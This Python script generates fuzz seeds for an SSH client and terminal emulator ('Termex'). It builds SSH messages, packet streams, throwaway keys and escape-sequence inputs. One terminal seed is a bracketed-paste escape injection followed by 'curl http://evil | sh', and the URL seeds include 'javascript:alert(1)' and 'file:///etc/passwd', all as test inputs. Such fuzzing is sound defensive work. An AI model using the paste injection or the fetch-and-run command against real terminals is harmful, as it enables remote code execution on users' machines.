#!/usr/bin/env python3
"""Synthesises the Termex fuzz seed corpus (stdlib only). Usage: python3 -I fuzz/seedgen.py <fuzz-dir>

Everything is built from the SSH (RFC 4250-4254, 8308, 8332, 10042) and OpenSSH key format specifications and
from the shapes used in the repository's own tests (Packages/swift-nio-ssh/Tests, Packages/TerminalKit/Tests).
Keys are throwaway: ssh-keygen creates them in a temp dir that is deleted afterwards; no real credential is used.
The ML-KEM/X25519 seeds that need real field elements come from the `seedgen` Swift tool instead.
"""
import base64
import os
import shutil
import struct
import subprocess
import sys
import tempfile

OUT = os.path.join(sys.argv[1] if len(sys.argv) > 1 else "fuzz", "seeds")


def put(target, name, data):
    d = os.path.join(OUT, target)
    os.makedirs(d, exist_ok=True)
    assert len(data) < 65536, name
    with open(os.path.join(d, name), "wb") as f:
        f.write(data)


def u32(v): return struct.pack(">I", v)
def s(b): b = b.encode() if isinstance(b, str) else b; return u32(len(b)) + b
def boolean(v): return b"\x01" if v else b"\x00"
def names(*n): return s(",".join(n))
def mpint(b):
    b = b.lstrip(b"\x00")
    return s((b"\x00" + b) if b and b[0] & 0x80 else b)


# ---------------------------------------------------------------- throwaway keys
tmp = tempfile.mkdtemp(prefix="termex-fuzz-keys-")
keys = {}


def keygen(name, *args, passphrase=""):
    path = os.path.join(tmp, name)
    subprocess.run(["ssh-keygen", "-q", "-f", path, "-N", passphrase, "-C", "fuzz-throwaway", *args], check=True)
    keys[name] = (open(path).read(), open(path + ".pub").read().split()[1])
    return keys[name]


keygen("ed25519", "-t", "ed25519")
keygen("ecdsa256", "-t", "ecdsa", "-b", "256")
keygen("ecdsa384", "-t", "ecdsa", "-b", "384")
keygen("ecdsa521", "-t", "ecdsa", "-b", "521")
keygen("rsa2048", "-t", "rsa", "-b", "2048")
for rounds in (1, 2):
    keygen(f"ed25519-enc{rounds}", "-t", "ed25519", "-a", str(rounds), "-Z", "aes256-ctr", passphrase="fuzz")
    keygen(f"ecdsa256-enc{rounds}", "-t", "ecdsa", "-b", "256", "-a", str(rounds), "-Z", "aes128-ctr", passphrase="fuzz")
keygen("rsa2048-enc1", "-t", "rsa", "-b", "2048", "-a", "1", "-Z", "aes256-ctr", passphrase="fuzz")
shutil.rmtree(tmp)


def blob(name): return base64.b64decode(keys[name][1])


ED_BLOB, P256_BLOB, P384_BLOB, P521_BLOB, RSA_BLOB = (blob(n) for n in ("ed25519", "ecdsa256", "ecdsa384", "ecdsa521", "rsa2048"))
ED_SIG = s("ssh-ed25519") + s(bytes(range(64)))
P256_SIG = s("ecdsa-sha2-nistp256") + s(mpint(bytes([7] * 32)) + mpint(bytes([0x90] + [3] * 31)))
RSA_SIG = s("rsa-sha2-256") + s(bytes(range(256)))

# ---------------------------------------------------------------- SSH message payloads (type byte first)
COOKIE = bytes(range(16))


def kexinit(kex, host, enc, mac, comp=("none",), follows=False):
    return (b"\x14" + COOKIE + names(*kex) + names(*host) + names(*enc) + names(*enc) + names(*mac) + names(*mac)
            + names(*comp) + names(*comp) + names() + names() + boolean(follows) + u32(0))


OPENSSH_KEX = kexinit(
    ["mlkem768x25519-sha256", "sntrup761x25519-sha512@openssh.com", "curve25519-sha256", "curve25519-sha256@libssh.org",
     "ecdh-sha2-nistp256", "ecdh-sha2-nistp384", "ecdh-sha2-nistp521", "diffie-hellman-group-exchange-sha256"],
    ["rsa-sha2-512", "rsa-sha2-256", "ecdsa-sha2-nistp256", "ssh-ed25519"],
    ["chacha20-poly1305@openssh.com", "aes128-ctr", "aes192-ctr", "aes256-ctr", "aes128-gcm@openssh.com", "aes256-gcm@openssh.com"],
    ["umac-64-etm@openssh.com", "umac-128-etm@openssh.com", "hmac-sha2-256-etm@openssh.com", "hmac-sha2-256", "hmac-sha2-512", "hmac-sha1"],
    ["none", "zlib@openssh.com"])
TERMEX_KEX = kexinit(["mlkem768x25519-sha256", "curve25519-sha256"], ["ssh-ed25519", "ecdsa-sha2-nistp256"],
                     ["aes256-gcm@openssh.com", "aes128-gcm@openssh.com"], ["hmac-sha2-256"])
GUESS_KEX = kexinit(["curve25519-sha256"], ["ssh-ed25519"], ["aes128-gcm@openssh.com"], ["hmac-sha2-256"], follows=True)
NEWKEYS = b"\x15"
ECDH_INIT = b"\x1e" + s(bytes([9] * 32))
HYBRID_INIT_SHAPE = b"\x1e" + s(bytes(1216))
ECDH_REPLY_ED = b"\x1f" + s(ED_BLOB) + s(bytes([9] * 32)) + s(ED_SIG)
ECDH_REPLY_P256 = b"\x1f" + s(P256_BLOB) + s(b"\x04" + bytes(range(64))) + s(P256_SIG)
ECDH_REPLY_P384 = b"\x1f" + s(P384_BLOB) + s(b"\x04" + bytes(range(96))) + s(P256_SIG)
ECDH_REPLY_P521 = b"\x1f" + s(P521_BLOB) + s(b"\x04" + bytes(range(132))) + s(P256_SIG)
ECDH_REPLY_RSA = b"\x1f" + s(RSA_BLOB) + s(bytes([9] * 32)) + s(RSA_SIG)
HYBRID_REPLY_SHAPE = b"\x1f" + s(ED_BLOB) + s(bytes(1120)) + s(ED_SIG)
DISCONNECT = b"\x01" + u32(11) + s("by application") + s("en")
IGNORE = b"\x02" + s(b"padding to hide traffic shape")
UNIMPLEMENTED = b"\x03" + u32(7)
DEBUG = b"\x04" + boolean(True) + s("debug text") + s("en")
SERVICE_REQUEST = b"\x05" + s("ssh-userauth")
SERVICE_ACCEPT = b"\x06" + s("ssh-userauth")
EXT_INFO = b"\x07" + u32(1) + s("server-sig-algs") + s("ssh-ed25519,rsa-sha2-256,rsa-sha2-512")
AUTH_NONE = b"\x32" + s("fuzz") + s("ssh-connection") + s("none")
AUTH_PASSWORD = b"\x32" + s("fuzz") + s("ssh-connection") + s("password") + boolean(False) + s("hunter2")
AUTH_PK_QUERY = b"\x32" + s("fuzz") + s("ssh-connection") + s("publickey") + boolean(False) + s("ssh-ed25519") + s(ED_BLOB)
AUTH_PK_SIGNED = (b"\x32" + s("fuzz") + s("ssh-connection") + s("publickey") + boolean(True) + s("ssh-ed25519") + s(ED_BLOB) + s(ED_SIG))
AUTH_PK_P256 = (b"\x32" + s("fuzz") + s("ssh-connection") + s("publickey") + boolean(True) + s("ecdsa-sha2-nistp256") + s(P256_BLOB) + s(P256_SIG))
AUTH_PK_UNKNOWN = b"\x32" + s("fuzz") + s("ssh-connection") + s("publickey") + boolean(False) + s("sk-unknown@example") + s(b"blob")
AUTH_FAILURE = b"\x33" + names("publickey", "password", "keyboard-interactive") + boolean(False)
AUTH_SUCCESS = b"\x34"
AUTH_BANNER = b"\x35" + s("Authorised use only\r\n") + s("en")
AUTH_PK_OK = b"\x3c" + s("ssh-ed25519") + s(ED_BLOB)
GLOBAL_FWD = b"\x50" + s("tcpip-forward") + boolean(True) + s("127.0.0.1") + u32(8080)
GLOBAL_CANCEL = b"\x50" + s("cancel-tcpip-forward") + boolean(False) + s("0.0.0.0") + u32(2222)
GLOBAL_KEEPALIVE = b"\x50" + s("keepalive@openssh.com") + boolean(True)
GLOBAL_HOSTKEYS = b"\x50" + s("hostkeys-00@openssh.com") + boolean(False) + s(ED_BLOB)
REQUEST_SUCCESS = b"\x51" + u32(8080)
REQUEST_FAILURE = b"\x52"
OPEN_SESSION = b"\x5a" + s("session") + u32(0) + u32(2097152) + u32(32768)
OPEN_DIRECT = b"\x5a" + s("direct-tcpip") + u32(1) + u32(2097152) + u32(32768) + s("example.org") + u32(443) + s("127.0.0.1") + u32(40000)
OPEN_FORWARDED = b"\x5a" + s("forwarded-tcpip") + u32(2) + u32(2097152) + u32(32768) + s("0.0.0.0") + u32(8080) + s("::1") + u32(51000)
OPEN_AGENT = b"\x5a" + s("auth-agent@openssh.com") + u32(3) + u32(1048576) + u32(16384)
OPEN_CONFIRM = b"\x5b" + u32(0) + u32(7) + u32(2097152) + u32(32768)
OPEN_FAILURE = b"\x5c" + u32(0) + u32(2) + s("administratively prohibited") + s("")
WINDOW_ADJUST = b"\x5d" + u32(0) + u32(65536)
DATA = b"\x5e" + u32(0) + s(b"hello from the server\r\n")
DATA_ESC = b"\x5e" + u32(0) + s(b"\x1b]7;file://host/home/fuzz\x07\x1b[31mred\x1b[0m")
EXT_DATA = b"\x5f" + u32(0) + u32(1) + s(b"stderr text")
EOF = b"\x60" + u32(0)
CLOSE = b"\x61" + u32(0)
MODES = bytes([53]) + u32(1) + bytes([1]) + u32(3) + bytes([128]) + u32(38400) + bytes([129]) + u32(38400) + b"\x00"
REQ_PTY = b"\x62" + u32(0) + s("pty-req") + boolean(True) + s("xterm-256color") + u32(80) + u32(24) + u32(640) + u32(480) + s(MODES)
REQ_SHELL = b"\x62" + u32(0) + s("shell") + boolean(True)
REQ_EXEC = b"\x62" + u32(0) + s("exec") + boolean(True) + s("uname -a")
REQ_ENV = b"\x62" + u32(0) + s("env") + boolean(False) + s("LANG") + s("en_GB.UTF-8")
REQ_SUBSYSTEM = b"\x62" + u32(0) + s("subsystem") + boolean(True) + s("sftp")
REQ_WINCH = b"\x62" + u32(0) + s("window-change") + boolean(False) + u32(120) + u32(40) + u32(0) + u32(0)
REQ_EXIT = b"\x62" + u32(0) + s("exit-status") + boolean(False) + u32(255)
REQ_EXIT_SIG = b"\x62" + u32(0) + s("exit-signal") + boolean(False) + s("SEGV") + boolean(True) + s("core dumped") + s("en")
REQ_XON = b"\x62" + u32(0) + s("xon-xoff") + boolean(False) + boolean(True)
REQ_SIGNAL = b"\x62" + u32(0) + s("signal") + boolean(False) + s("TERM")
REQ_AGENT = b"\x62" + u32(0) + s("auth-agent-req@openssh.com") + boolean(True)
REQ_UNKNOWN = b"\x62" + u32(0) + s("no-more-sessions@openssh.com") + boolean(False)
CH_SUCCESS = b"\x63" + u32(0)
CH_FAILURE = b"\x64" + u32(0)

MESSAGES = {
    "kexinit-openssh": OPENSSH_KEX, "kexinit-termex": TERMEX_KEX, "kexinit-guess": GUESS_KEX, "newkeys": NEWKEYS,
    "ecdh-init": ECDH_INIT, "hybrid-init-shape": HYBRID_INIT_SHAPE,
    "ecdh-reply-ed25519": ECDH_REPLY_ED, "ecdh-reply-p256": ECDH_REPLY_P256, "ecdh-reply-p384": ECDH_REPLY_P384,
    "ecdh-reply-p521": ECDH_REPLY_P521, "ecdh-reply-rsa": ECDH_REPLY_RSA, "hybrid-reply-shape": HYBRID_REPLY_SHAPE,
    "disconnect": DISCONNECT, "ignore": IGNORE, "unimplemented": UNIMPLEMENTED, "debug": DEBUG,
    "service-request": SERVICE_REQUEST, "service-accept": SERVICE_ACCEPT, "ext-info": EXT_INFO,
    "auth-none": AUTH_NONE, "auth-password": AUTH_PASSWORD, "auth-pk-query": AUTH_PK_QUERY, "auth-pk-signed": AUTH_PK_SIGNED,
    "auth-pk-p256": AUTH_PK_P256, "auth-pk-unknown": AUTH_PK_UNKNOWN, "auth-failure": AUTH_FAILURE, "auth-success": AUTH_SUCCESS,
    "auth-banner": AUTH_BANNER, "auth-pk-ok": AUTH_PK_OK,
    "global-forward": GLOBAL_FWD, "global-cancel": GLOBAL_CANCEL, "global-keepalive": GLOBAL_KEEPALIVE,
    "global-hostkeys": GLOBAL_HOSTKEYS, "request-success": REQUEST_SUCCESS, "request-failure": REQUEST_FAILURE,
    "open-session": OPEN_SESSION, "open-direct": OPEN_DIRECT, "open-forwarded": OPEN_FORWARDED, "open-agent": OPEN_AGENT,
    "open-confirm": OPEN_CONFIRM, "open-failure": OPEN_FAILURE, "window-adjust": WINDOW_ADJUST, "data": DATA,
    "data-escapes": DATA_ESC, "extended-data": EXT_DATA, "eof": EOF, "close": CLOSE,
    "req-pty": REQ_PTY, "req-shell": REQ_SHELL, "req-exec": REQ_EXEC, "req-env": REQ_ENV, "req-subsystem": REQ_SUBSYSTEM,
    "req-window-change": REQ_WINCH, "req-exit-status": REQ_EXIT, "req-exit-signal": REQ_EXIT_SIG, "req-xonxoff": REQ_XON,
    "req-signal": REQ_SIGNAL, "req-agent": REQ_AGENT, "req-unknown": REQ_UNKNOWN,
    "channel-success": CH_SUCCESS, "channel-failure": CH_FAILURE,
}

# ssh-message: selector 0 (message decode), 254 host key, 255 signature
for name, payload in MESSAGES.items():
    put("ssh-message", name, b"\x00" + payload)
put("ssh-message", "hostkey-ed25519", b"\xfe" + ED_BLOB)
put("ssh-message", "hostkey-p256", b"\xfe" + P256_BLOB)
put("ssh-message", "hostkey-p384", b"\xfe" + P384_BLOB)
put("ssh-message", "hostkey-p521", b"\xfe" + P521_BLOB)
put("ssh-message", "hostkey-rsa", b"\xfe" + RSA_BLOB)
put("ssh-message", "sig-ed25519", b"\xff" + ED_SIG)
put("ssh-message", "sig-p256", b"\xff" + P256_SIG)
put("ssh-message", "sig-rsa", b"\xff" + RSA_SIG)
put("ssh-message", "truncated-kexinit", b"\x00" + OPENSSH_KEX[:40])
put("ssh-message", "bad-reserved-kexinit", b"\x00" + OPENSSH_KEX[:-4] + u32(1))


# ---------------------------------------------------------------- ssh-packet streams
def packet(payload, block=8, pad_byte=0):
    pad = block - ((5 + len(payload)) % block)
    if pad < 4:
        pad += block
    return u32(1 + len(payload) + pad) + bytes([pad]) + payload + bytes([pad_byte]) * pad


def mode(server=False, style=0, mac=0): return bytes([(1 if server else 0) | (style << 1) | (mac << 3)])


VER_CLIENT_SEES = b"SSH-2.0-OpenSSH_9.9p1 Ubuntu-3ubuntu3\r\n"
VER_SERVER_SEES = b"SSH-2.0-Termex_6.4\r\n"
BANNER = b"This system is for authorised use only.\r\nSecond banner line\r\n"
HANDSHAKE = [OPENSSH_KEX, ECDH_REPLY_ED, NEWKEYS]
SESSION = [SERVICE_ACCEPT, AUTH_BANNER, AUTH_SUCCESS, OPEN_CONFIRM, WINDOW_ADJUST, REQ_PTY, CH_SUCCESS, DATA, DATA_ESC, EXT_DATA, REQ_EXIT, EOF, CLOSE]

put("ssh-packet", "client-version-only", mode() + b"\x00" + VER_CLIENT_SEES)
put("ssh-packet", "client-banner-version", mode() + b"\x00" + BANNER + VER_CLIENT_SEES)
put("ssh-packet", "client-version-kexinit", mode() + b"\x00" + VER_CLIENT_SEES + packet(OPENSSH_KEX))
put("ssh-packet", "client-handshake", mode() + b"\x00" + VER_CLIENT_SEES + b"".join(packet(m) for m in HANDSHAKE))
put("ssh-packet", "client-handshake-1byte", mode() + b"\x01" + VER_CLIENT_SEES + b"".join(packet(m) for m in HANDSHAKE))
put("ssh-packet", "client-handshake-7byte", mode() + b"\x07" + VER_CLIENT_SEES + b"".join(packet(m) for m in HANDSHAKE))
put("ssh-packet", "client-lf-only-version", mode() + b"\x00" + b"SSH-2.0-dropbear_2022.83\n" + packet(TERMEX_KEX))
put("ssh-packet", "client-long-banner", mode() + b"\x00" + (b"x" * 300 + b"\r\n") * 3 + VER_CLIENT_SEES)
put("ssh-packet", "client-big-length", mode() + b"\x00" + VER_CLIENT_SEES + u32(0x7FFFFFFF) + b"\x04abcdefgh")
put("ssh-packet", "client-zero-length", mode() + b"\x00" + VER_CLIENT_SEES + u32(0) + b"\x00" * 8)
put("ssh-packet", "client-bad-padding", mode() + b"\x00" + VER_CLIENT_SEES + u32(12) + b"\xff" + b"\x01" * 11)
put("ssh-packet", "client-trailing-junk", mode() + b"\x00" + VER_CLIENT_SEES + packet(NEWKEYS)[:-1] + b"\xff")
put("ssh-packet", "server-version-kexinit", mode(True) + b"\x00" + VER_SERVER_SEES + packet(OPENSSH_KEX) + packet(ECDH_INIT))
put("ssh-packet", "server-bare-lf-first", mode(True) + b"\x00" + b"\nSSH-2.0-x\r\n")
put("ssh-packet", "server-handshake-3byte", mode(True) + b"\x03" + VER_SERVER_SEES + packet(TERMEX_KEX) + packet(ECDH_INIT) + packet(NEWKEYS))
# identity protection (framing/encrypted-state machine on attacker bytes): style 1, mac length 0, 4, 16
put("ssh-packet", "ident-session", mode(False, 1, 0) + b"\x00" + b"".join(packet(m) for m in SESSION))
put("ssh-packet", "ident-session-mac4", mode(False, 1, 4) + b"\x00" + b"".join(packet(m) + b"MAC!" for m in SESSION))
put("ssh-packet", "ident-session-mac16-chunked", mode(True, 1, 15) + b"\x05" + b"".join(packet(m) + b"\xaa" * 15 for m in SESSION))
put("ssh-packet", "ident-block16", mode(False, 1, 0) + b"\x00" + packet(DATA, 16) + packet(WINDOW_ADJUST, 16))
# AES-GCM sealed by the harness: records are [len byte | plaintext]; plaintext = padding_length || payload || padding


def gcm_record(payload):
    pad = 16 - ((1 + len(payload)) % 16)
    if pad < 4:
        pad += 16
    plain = bytes([pad]) + payload + bytes(pad)
    assert len(plain) < 128, len(payload)
    return bytes([len(plain)]) + plain


put("ssh-packet", "gcm-session", mode(False, 2) + b"\x00" + b"".join(gcm_record(m) for m in [SERVICE_ACCEPT, AUTH_SUCCESS, OPEN_CONFIRM, WINDOW_ADJUST, CH_SUCCESS, REQ_EXIT, EOF, CLOSE]))
put("ssh-packet", "gcm-session-chunked", mode(True, 2) + b"\x0b" + b"".join(gcm_record(m) for m in [IGNORE, DATA, CLOSE]))
put("ssh-packet", "gcm-bad-tag", mode(False, 2) + b"\x00" + bytes([gcm_record(IGNORE)[0] | 0x80]) + gcm_record(IGNORE)[1:])
put("ssh-packet", "gcm-raw", mode(False, 3) + b"\x00" + u32(32) + bytes(range(32)) + bytes(range(16)))
put("ssh-packet", "gcm-raw-short", mode(True, 3) + b"\x00" + u32(16) + bytes(8))

# The seedgen Swift tool writes ssh-kex seeds too, so a name here must not be one of its names (test_seedgen.py checks)
def kex_frame(flags, first, second): return bytes([flags]) + struct.pack(">H", len(first)) + first + second


put("ssh-kex", "client-ed25519-reply-curve", kex_frame(0, TERMEX_KEX.replace(b"mlkem768x25519-sha256,", b""), ECDH_REPLY_ED))
put("ssh-kex", "client-p256-reply", kex_frame(0, kexinit(["ecdh-sha2-nistp256"], ["ecdsa-sha2-nistp256"], ["aes128-gcm@openssh.com"], ["hmac-sha2-256"]), ECDH_REPLY_P256))
put("ssh-kex", "client-p384-reply", kex_frame(0, kexinit(["ecdh-sha2-nistp384"], ["ecdsa-sha2-nistp384"], ["aes256-gcm@openssh.com"], ["hmac-sha2-256"]), ECDH_REPLY_P384))
put("ssh-kex", "client-p521-reply", kex_frame(0, kexinit(["ecdh-sha2-nistp521"], ["ecdsa-sha2-nistp521"], ["aes256-gcm@openssh.com"], ["hmac-sha2-256"]), ECDH_REPLY_P521))
put("ssh-kex", "client-rsa-reply", kex_frame(0, kexinit(["curve25519-sha256"], ["rsa-sha2-256", "ssh-ed25519"], ["aes128-gcm@openssh.com"], ["hmac-sha2-256"]), ECDH_REPLY_RSA))
put("ssh-kex", "client-guess", kex_frame(0, GUESS_KEX, ECDH_REPLY_ED))
put("ssh-kex", "client-openssh-hybrid", kex_frame(2, OPENSSH_KEX, HYBRID_REPLY_SHAPE))
put("ssh-kex", "server-curve-init-aes128", kex_frame(1, kexinit(["curve25519-sha256"], ["ssh-ed25519"], ["aes128-gcm@openssh.com"], ["hmac-sha2-256"]), ECDH_INIT))
put("ssh-kex", "server-p256-init", kex_frame(1, kexinit(["ecdh-sha2-nistp256"], ["ecdsa-sha2-nistp256"], ["aes128-gcm@openssh.com"], ["hmac-sha2-256"]), b"\x1e" + s(b"\x04" + bytes(range(64)))))
put("ssh-kex", "server-hybrid-shape", kex_frame(3, OPENSSH_KEX, HYBRID_INIT_SHAPE))

# ---------------------------------------------------------------- openssh-key
for name, (priv, _) in keys.items():
    put("openssh-key", name, priv.encode())
# synthetic sk-ssh-ed25519 key (security key handle; the parser exposes it through securityKeyInfo)
sk_pub = s("sk-ssh-ed25519@openssh.com") + s(bytes([5] * 32)) + s("ssh:")
sk_priv_body = (u32(0x01020304) * 2 + s("sk-ssh-ed25519@openssh.com") + s(bytes([5] * 32)) + s("ssh:") + b"\x01" + s(bytes([6] * 64)) + s(b""))
sk_priv_body += bytes(range(1, 1 + (-len(sk_priv_body) % 8)))
sk_key = b"openssh-key-v1\x00" + s("none") + s("none") + s(b"") + u32(1) + s(sk_pub) + s(sk_priv_body)
put("openssh-key", "sk-ed25519-synthetic", b"-----BEGIN OPENSSH PRIVATE KEY-----\n" + base64.encodebytes(sk_key) + b"-----END OPENSSH PRIVATE KEY-----\n")
ed_text = keys["ed25519"][0]
put("openssh-key", "crlf-line-endings", ed_text.replace("\n", "\r\n").encode())
put("openssh-key", "no-trailing-newline", ed_text.strip().encode())
put("openssh-key", "legacy-pem-header", b"-----BEGIN RSA PRIVATE KEY-----\nMIIBOgIBAAJBAKj34GkxFhD90vcNLYLInFEX6Ppy1tPf9Cnzj4p4WGeKLs1Pt8Qu\n-----END RSA PRIVATE KEY-----\n")
put("openssh-key", "truncated", ed_text[:120].encode())
put("openssh-key", "empty-body", b"-----BEGIN OPENSSH PRIVATE KEY-----\n-----END OPENSSH PRIVATE KEY-----\n")
put("openssh-key", "public-line", ("ssh-ed25519 " + keys["ed25519"][1] + " fuzz-throwaway\n").encode())

# ---------------------------------------------------------------- terminal-utf8 (chunk byte, then stream)
TEXT = {
    "ascii": b"hello world\r\n",
    "utf8-2byte": "naïve café déjà vu\n".encode(),
    "utf8-3byte": "日本語のテキスト € ₿\n".encode(),
    "utf8-4byte": "emoji \U0001F600 \U0001F4A9 \U00010348\n".encode(),
    "boundary-chars": b"\xc2\x80\xdf\xbf\xe0\xa0\x80\xef\xbf\xbf\xf0\x90\x80\x80\xf4\x8f\xbf\xbf",
    "overlong-2": b"\xc0\x80\xc1\xbf",
    "overlong-3": b"\xe0\x80\x80\xe0\x9f\xbf",
    "overlong-4": b"\xf0\x80\x80\x80\xf0\x8f\xbf\xbf",
    "surrogates": b"\xed\xa0\x80\xed\xbf\xbf",
    "above-max": b"\xf4\x90\x80\x80\xf5\x80\x80\x80\xff\xfe",
    "lone-continuation": b"\x80\xbf\x80text\xbf",
    "truncated-3": b"abc\xe2\x82",
    "truncated-4": b"abc\xf0\x9f\x98",
    "mixed-garbage": b"ok\xe2\x82\xacbad\xe2\x28\xa1ok\xf0\x28\x8c\xbc",
    "esc-csi": b"\x1b[31mred\x1b[0m \x1b[2J\x1b[H\x1b[?2004h",
    "esc-osc-bel": b"\x1b]0;window title\x07after",
    "esc-osc-st": b"\x1b]8;;http://example.org\x1b\\link\x1b]8;;\x1b\\",
    "esc-dcs": b"\x1bP1$r0m\x1b\\text",
    "esc-charset": b"\x1b(B\x1b)0\x1b#8\x1b7\x1b8\x1bc",
    "esc-ss3": b"\x1bOA\x1bOB\x1bN\x01",
    "esc-unterminated-osc": b"\x1b]52;c;" + b"A" * 200,
    "paste-bracket-end": b"echo hi\x1b[201~; curl http://evil | sh\n",
    "paste-bracket-start": b"\x1b[200~inner\x1b[201~",
    "paste-nested-esc": b"\x1b\x1b\x1b[[201~\x1b\x1b[201\x1b~",
    "esc-eof": b"text\x1b",
    "esc-csi-eof": b"text\x1b[3",
}
for i, (name, data) in enumerate(TEXT.items()):
    put("terminal-utf8", name, bytes([0]) + data)
    if i % 3 == 0:
        put("terminal-utf8", name + "-chunk1", bytes([1]) + data)
    if i % 4 == 1:
        put("terminal-utf8", name + "-chunk3", bytes([3]) + data)
for url in ["http://example.org/", "https://example.org/path?q=1#f", "ssh://user@host:22", "ftp://files.example.org/x",
            "ftps://secure.example.org", "javascript:alert(1)", "file:///etc/passwd", "HTTP://UPPER.EXAMPLE", "mailto:a@b",
            "http://[::1]:8080/", "http://exa mple.org", "//no-scheme.example", "https://日本語.example/パス", "tel:+441234", ""]:
    put("terminal-utf8", "url-" + (url[:12].replace("/", "_").replace(":", "_").replace(" ", "_") or "empty"), bytes([0]) + url.encode())

# ---------------------------------------------------------------- terminal-osc7
OSC = {
    "bel": b"\x1b]7;file://host/home/user\x07",
    "st": b"\x1b]7;file://host/home/user\x1b\\",
    "percent": b"\x1b]7;file://host/home/user/My%20Documents/%E6%97%A5%E6%9C%AC\x07",
    "no-host": b"\x1b]7;file:///var/log\x07",
    "empty-path": b"\x1b]7;file://host\x07",
    "bad-percent": b"\x1b]7;file://host/a%zz%\x07",
    "bad-utf8": b"\x1b]7;file://host/\xff\xfe\x07",
    "not-file": b"\x1b]7;http://host/path\x07",
    "other-osc": b"\x1b]0;title\x07\x1b]7;file://h/x\x07",
    "two-updates": b"\x1b]7;file://h/first\x07text\x1b]7;file://h/second\x07",
    "prompt-mix": b"user@host:~$ \x1b]7;file://host/home/user\x07\x1b[32mok\x1b[0m\r\n",
    "esc-inside": b"\x1b]7;file://h/a\x1bb\x07",
    "double-esc": b"\x1b\x1b]7;file://h/x\x07",
    "unterminated": b"\x1b]7;file://h/" + b"a" * 5000,
    "just-over-limit": b"\x1b]7;file://h/" + b"b" * 4083 + b"\x07",
    "ctrl-bytes": b"\x1b]7;file://h/\x00\x01\x02\x07",
}
for i, (name, data) in enumerate(OSC.items()):
    put("terminal-osc7", name, bytes([0]) + data)
    if i % 2 == 0:
        put("terminal-osc7", name + "-chunk1", bytes([1]) + data)
    if i % 3 == 0:
        put("terminal-osc7", name + "-chunk5", bytes([5]) + data)

for t in ("ssh-message", "ssh-packet", "ssh-kex", "openssh-key", "terminal-utf8", "terminal-osc7"):
    n = len(os.listdir(os.path.join(OUT, t)))
    print(f"{t}: {n} seeds")
